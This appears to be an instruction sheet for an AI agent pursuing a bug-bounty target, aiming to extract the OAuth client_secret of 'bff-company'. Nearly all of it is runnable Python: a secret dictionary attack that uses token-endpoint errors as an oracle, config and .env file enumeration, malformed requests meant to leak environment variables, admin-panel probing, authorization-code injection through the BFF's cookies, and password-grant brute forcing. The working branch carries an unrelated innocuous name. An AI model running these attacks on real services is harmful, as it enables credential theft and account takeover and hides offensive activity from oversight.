# Pass 58 — Secret Extraction

**Target:** `FLAGPROJECT-MSH5B19R` — €51,337.
**Branch:** `claude/jsonrpc-relay-resilience-yhzj9q`
**Predecessor:** Pass 57 Track C3 produced VALID IdP-signed authorization codes for `bff-company` carrying `scope=openid company_api`. The only thing standing between us and the token is `bff-company`'s `client_secret`. This pass hunts the secret.

**What we know is true (empirically, this session):**
- IdP accepts the `claims=` parameter on `/connect/authorize` with `client_id=bff-company`.
- With our IdP SSO cookie, the IdP returned 4 authorization codes bound to `scope=openid company_api`.
- `/connect/token` exchange with those codes fails with `invalid_client` — because we lack the secret.
- `/signin-oidc-company` returns 503 — because it wants correlation + nonce cookies the BFF sets only when it initiates.
- JWT crypto is hardened (2048-bit RSA, RS256-only, no `none`, no HS256). The crypto track is closed.
- `grant_types_supported` includes BOTH `urn:ietf:params:oauth:grant-type:token-exchange` AND `password`.

**The entire attack now reduces to this one string.** We don't need another scope, another role, another endpoint. We need one shared secret.

---

## Setup

```python
import asyncio, re, json, urllib.parse, base64
from playwright.async_api import async_playwright

# Reuse req() helper from pass 57. Add retry-on-timeout since CloudFront
# has been flaky; 3 attempts with 3s backoff.
```

---

## Track S1 — Common / default secret dictionary

Fastest and cheapest. Many sandboxes ship with dev-easy secrets. One targeted 20-string test on the token endpoint.

```python
CANDIDATE_SECRETS = [
    # Default-ish
    'secret', 'secret1', 'password', 'changeme', 'development',
    # Client-id-derived
    'bff-company', 'bff-company-secret', 'bff_company_secret',
    'bff-company-dev', 'bff-company-pwn',
    # Intigriti-derived
    'intigriti', 'intigriti-secret', 'intigriti-sandbox',
    'pwn', 'pwn-secret', 'pwn.intigriti',
    'flagproject', 'flagproject-secret',
    # Common formats
    '00000000-0000-0000-0000-000000000000',
    'ffffffff-ffff-ffff-ffff-ffffffffffff',
    'example', 'test', 'demo',
    # ENV-style
    'BFF_COMPANY_CLIENT_SECRET',
]

# Use one of the authorization codes we already issued, OR mint a fresh one.
# A SPENT code returns "invalid_grant", a WRONG-SECRET attempt returns
# "invalid_client", and a RIGHT-SECRET attempt with a fresh code succeeds.
# For this dictionary pass we don't need fresh codes — invalid_client vs
# invalid_grant is the oracle.
code = '<any previously-issued bff-company code, even spent>'
redirect_uri = 'https://app.pwn.intigriti.rocks/signin-oidc-company'

for secret in CANDIDATE_SECRETS:
    r = await req('POST', 'https://login.pwn.intigriti.rocks/connect/token',
        headers={'Content-Type': 'application/x-www-form-urlencoded'},
        body=urllib.parse.urlencode({
            'grant_type': 'authorization_code',
            'code': code,
            'client_id': 'bff-company',
            'client_secret': secret,
            'redirect_uri': redirect_uri,
            'code_verifier': '<verifier from pass 57>',
        }))
    err = None
    try:
        j = json.loads(r['body'])
        err = j.get('error')
    except: pass
    print(f"  secret={secret!r}: {r['status']} error={err} body={r['body'][:200]}")
    # invalid_grant = correct secret, consumed/stale code (BINGO signal)
    # invalid_client = wrong secret
    # unauthorized_client = right secret but wrong grant for this client
    await asyncio.sleep(2.5)
```

**Oracle interpretation:**
- `invalid_client` → wrong secret, keep going.
- `invalid_grant` → **RIGHT SECRET, stale code.** Immediately mint a fresh code via pass 57's C3 flow and exchange it with this secret.
- `unauthorized_client` → right secret, wrong grant. Switch grant.
- Any other error → novel signal, investigate.

---

## Track S2 — Secret in configuration / env leakage

### S2a — Enumerate configuration endpoints exhaustively

```python
CONFIG_PATHS = [
    '/appsettings.json', '/appsettings.Development.json',
    '/appsettings.Production.json', '/appsettings.local.json',
    '/web.config', '/.env', '/.env.local', '/.env.production',
    '/config.json', '/config/clients.json', '/config/oidc.json',
    '/clients.json', '/secrets.json',
    '/api/configuration/clients', '/api/configuration/oidc',
    '/api/configuration/secrets', '/api/configuration/integrations',
    '/api/configuration/env', '/api/configuration/settings',
    '/api/configuration/clients/bff-company',
    '/api/configuration/oauth',
    '/researcher/appsettings.json',
    '/researcher/config.json',
    '/researcher/assets/config/secrets.json',
    '/.well-known/clients.json',
    '/.well-known/oauth-clients.json',
]
for path in CONFIG_PATHS:
    for host in ['https://app.pwn.intigriti.rocks',
                 'https://login.pwn.intigriti.rocks',
                 'https://api.pwn.intigriti.rocks']:
        r = await req('GET', host + path)
        if r['status'] == 200:
            if 'secret' in r['body'].lower() or 'client' in r['body'].lower():
                print(f"  !!! {host}{path}: {r['status']}")
                print(f"    {r['body'][:3000]}")
            else:
                print(f"  {host}{path}: {r['status']} len={len(r['body'])}")
        await asyncio.sleep(2.5)
```

### S2b — Force a 500 that leaks env

Nest.js default ErrorFilter leaks route handlers. If we can force one on an endpoint whose handler reads from `process.env`, we might see the env in the response:

```python
# Give the agents backend malformed input that should crash
MALFORMED_PAYLOADS = [
    # A JSON body on a non-JSON endpoint
    ('POST', '/api/agents/submission-draft-gate/drafts/review',
     'Content-Type:application/json', '{"a":"\x00\x01"}'),
    # A huge body
    ('POST', '/api/agents/submission-draft-gate/drafts/review',
     'Content-Type:application/json', 'x' * 100000),
    # A circular JSON (triggers stringify crash in some handlers)
    # A query param with a gigantic number
    ('GET', '/api/agents/submission-draft-gate/drafts/' + 'a' * 10000 + '/review',
     None, None),
    # Path with newlines
    ('GET', '/api/agents/submission-draft-gate/drafts/%0A%0D/review', None, None),
]
for verb, path, ct, body in MALFORMED_PAYLOADS:
    headers = {'X-Intigriti-Username': 'treyky'}
    if ct: headers['Content-Type'] = ct.split(':')[1]
    r = await req(verb, path, headers=headers, body=body)
    if r['status'] in (500, 502):
        print(f"\n  !!! {verb} {path}: {r['status']}")
        print(f"    {r['body'][:3000]}")
    await asyncio.sleep(2.5)
```

Look specifically for:
- Any stack trace containing `client_secret`, `bffCompany`, `BffCompanyClientSecret`.
- Environment variable names (even without values) — tells us what's keyed where.

---

## Track S3 — IdP admin UI probing

Duende IdentityServer ships with Duende.IdentityServer.Admin. If it's deployed and not firewalled, it exposes client detail pages that show secrets to logged-in admins. A misconfig that allows anon access is a sandbox-ism we should check for.

```python
# On login.pwn.intigriti.rocks, probe admin paths
ADMIN_PATHS = [
    '/admin', '/admin/', '/admin/index', '/admin/clients',
    '/admin/clients/bff-company',
    '/manage', '/manage/', '/manage/clients', '/manage/clients/bff-company',
    '/identity', '/identity/manage', '/identityserver',
    '/is4admin', '/is-admin', '/dashboard',
    '/clients', '/clients/bff-company',
    '/.well-known/openid-configuration/clients',
    # Common Duende admin paths
    '/configuration', '/configuration/clients',
    '/Account/Admin', '/Admin/Clients', '/Admin/Clients/bff-company',
]
for path in ADMIN_PATHS:
    r = await req('GET', 'https://login.pwn.intigriti.rocks' + path)
    # Any non-404, non-catch-all response is a signal
    if r['status'] not in (404,) and len(r['body']) != 234621:  # catch-all length
        print(f"  {path}: {r['status']} len={len(r['body'])}")
        print(f"    {r['body'][:1000]}")
    await asyncio.sleep(2.5)
```

Also check whether a DIFFERENT subdomain hosts admin:

```python
# Sandbox-common admin subdomains
for sub in ['admin', 'is4-admin', 'manage', 'console', 'dashboard',
            'portal', 'is-admin', 'duende']:
    url = f'https://{sub}.pwn.intigriti.rocks/'
    r = await req('GET', url)
    print(f"  {url}: {r['status']} len={len(r['body'])}")
    await asyncio.sleep(2.5)
```

---

## Track S4 — Use the BFF to exchange for us

If we can MAKE the BFF initiate the bff-company flow (so it sets the correlation + nonce cookies in our session), we can then feed our injected authorization code to `/signin-oidc-company` with THE CORRECT cookies attached. The BFF will do the exchange on our behalf, using ITS stored secret.

### S4a — Trigger `/auth/company` and capture ALL cookies

```python
# Fresh context, with researcher cookies loaded
# Clear existing BFF cookies first to force a fresh init
cookies_before = await page.evaluate("() => document.cookie")

# Call /auth/company and capture every Set-Cookie along the chain
responses = []
async def collect(r):
    hdrs = {k.lower(): v for k, v in (await r.all_headers()).items()}
    if 'set-cookie' in hdrs:
        responses.append({'url': r.url, 'set_cookie': hdrs['set-cookie']})
page.on('response', collect)

try:
    await page.goto('https://app.pwn.intigriti.rocks/auth/company?returnUrl=/',
                    wait_until='networkidle', timeout=15000)
except: pass

for r in responses:
    print(f"  Set-Cookie @ {r['url']}:")
    print(f"    {r['set_cookie'][:500]}")

cookies_after = await page.evaluate("() => document.cookie")
new_cookies = set(cookies_after.split('; ')) - set(cookies_before.split('; '))
print(f"\n  New cookies: {new_cookies}")
```

Look specifically for `__Secure-Intigriti.OpenIdConnect.Correlation` and `.Nonce` in Set-Cookie headers from the response chain. The BFF sets them BEFORE short-circuiting on role — if they persist in our jar when the short-circuit fires, we have what we need.

### S4b — Replay with fresh code + the captured correlation/nonce

```python
# Mint a fresh bff-company code via pass 57's C3 flow
# (direct /connect/authorize with claims= param and IdP SSO cookies)
fresh_code, fresh_state = '<from C3 flow>', '<from C3 flow>'

# POST it to /signin-oidc-company with our captured BFF cookies
# The state we use here MUST match what the BFF generated when it set
# the correlation cookie. If the BFF stored state in the cookie itself,
# we extract it and feed it back. If stored server-side keyed on the
# correlation ID, we use that correlation ID.

r = await req('POST', '/signin-oidc-company',
    headers={'Content-Type': 'application/x-www-form-urlencoded'},
    body=urllib.parse.urlencode({
        'code': fresh_code,
        'state': '<correlation-cookie-derived state>',
        'session_state': '<from the C3 flow>',
    }))
print(f"  /signin-oidc-company replay: {r['status']}")
print(f"    body: {r['body'][:2000]}")
print(f"    cookies after: {await page.evaluate('() => document.cookie')}")
```

If this succeeds — we got the BFF to exchange our code using its stored secret. Check `/bff/user` immediately.

---

## Track S5 — Prefix oracle on the secret

Low-bandwidth but survivable. The token endpoint's response time for `client_secret_basic` auth can leak via timing side-channel in some implementations (the HMAC compare isn't constant-time in old frameworks). Not pursuing this in pass 58 unless S1-S4 all fail. Noted for completeness.

---

## Track S6 — The `password` grant angle

`grant_types_supported` includes `password`. We've been attacking it via bff-init. We haven't tried bff-company/bff-researcher directly with a RESEARCHER'S known password + the client_secret dictionary from S1.

```python
# Our researcher's credentials
username = 'treykyctfmain'
password = '<researcher password, you have this>'

for client_id in ['bff-company', 'bff-researcher', 'bff-init', 'bff-support']:
    for secret in CANDIDATE_SECRETS:
        r = await req('POST', 'https://login.pwn.intigriti.rocks/connect/token',
            headers={'Content-Type': 'application/x-www-form-urlencoded'},
            body=urllib.parse.urlencode({
                'grant_type': 'password',
                'username': username,
                'password': password,
                'client_id': client_id,
                'client_secret': secret,
                'scope': 'company_api',
            }))
        if 'access_token' in r['body']:
            print(f"  !!! {client_id} with secret={secret!r}: SUCCESS")
            print(f"    {r['body'][:3000]}")
            break
        elif 'invalid_client' not in r['body']:
            print(f"  {client_id} secret={secret!r}: {r['status']} {r['body'][:200]}")
        await asyncio.sleep(2.5)
```

**Any response that isn't `invalid_client` is a hit** — password grant with the right client+secret might succeed even on a researcher identity if the client allows cross-role scopes.

---

## Parallel: Track A + Track B retry (from pass 57)

### Track A retry

The pass 57 attempt to grep main.js for /api/ references was aborted when CF edges flaked. Retry:

```python
# Full chunk grep + verb matrix on every discovered route (as in pass 57 A1-A3)
# Priority targets:
#   /api/agents/submission-draft-gate/* (we know this backend is live)
#   /api/communication/* (never probed)
#   /api/configuration/* subroutes beyond industries/skills
```

### Track B retry

```python
# mentionableUsers on LCFAL1ZA + both drafts
# Full /api/communication/* enumeration
# Fetch the 3d4308ec-... draft (never opened)
```

Non-destructive, cheap — run in parallel with S1.

---

## Reporting rules

For every attempted secret value:
- Record `(client_id, secret, grant_type, error, status)`.
- Flag ANY response that isn't `invalid_client`.

For every leak-probe (S2, S3):
- Any non-404, non-standard-catch-all response → paste full body.

For S4:
- Full cookie jar before and after `/auth/company`.
- Every Set-Cookie header from every redirect in the chain.

For Track A + B:
- Keep pass 57's reporting rules.

**The flag is one string away. Find the string.**

---

## Operational

- Branch: `claude/jsonrpc-relay-resilience-yhzj9q`
- Rate: 1 req/2.5s minimum
- Headers: `X-Intigriti-Username: treyky`
- Cookies: main.cookies + idp.cookies
- Flag string → scratchpad only
- Any secret value found → scratchpad only (treat secrets like flag strings)
- Report: per-track, structured
